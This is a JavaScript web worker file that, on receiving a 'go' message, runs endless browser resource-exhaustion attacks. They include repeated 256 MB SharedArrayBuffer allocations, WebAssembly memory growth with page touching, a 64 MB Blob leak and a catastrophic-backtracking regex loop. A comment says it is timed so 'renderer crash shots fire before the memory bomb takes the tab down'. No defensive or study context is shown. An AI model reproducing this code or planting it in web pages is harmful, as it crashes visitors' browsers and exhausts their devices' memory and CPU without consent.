'use strict';

let keep = [];

function touchPages(view) {
    for (let i = 0; i < view.length; i += 4096) {
        view[i] = (i & 255) | 1;
    }
}

function sabBomb() {
    while (true) {
        const sab = new SharedArrayBuffer(1024 * 1024 * 256);
        const v = new Float64Array(sab);
        for (let i = 0; i < v.length; i++) {
            v[i] = Math.tan(Math.random()) * Math.exp(Math.random());
        }
        keep.push(v);
    }
}

function wasmBomb() {
    while (true) {
        try {
            const mem = new WebAssembly.Memory({ initial: 16384, maximum: 65536 });
            try { mem.grow(65536 - 16384); } catch (e) {}
            const view = new Uint8Array(mem.buffer);
            touchPages(view);
            keep.push(mem);
            keep.push(view);
        } catch (e) {
            try {
                const a = new Float64Array(8 * 1024 * 1024);
                for (let i = 0; i < a.length; i += 64) {
                    a[i] = Math.random();
                }
                keep.push(a);
            } catch (e2) {
                try {
                    keep.push(new Array(262144).fill('x'.repeat(1024)));
                } catch (e3) {}
            }
        }
    }
}

function blobLeak() {
    while (true) {
        try {
            keep.push(new Blob([new Uint8Array(1024 * 1024 * 64)]));
        } catch (e) {
            return;
        }
    }
}

function regexBomb() {
    const evil = /(a+)+$/;
    const s = 'a'.repeat(40) + '!';
    while (true) {
        try { evil.test(s); } catch (e) {}
    }
}

self.onmessage = function (event) {
    if (event.data !== 'go') return;

    // let the renderer crash shots fire before the memory bomb takes the tab down
    setTimeout(function () {
        if (typeof SharedArrayBuffer !== 'undefined') {
            try { sabBomb(); } catch (e) {}
        }

        try { wasmBomb(); } catch (e) {}

        try { blobLeak(); } catch (e) {}

        try { regexBomb(); } catch (e) {}
    }, 1500);
};
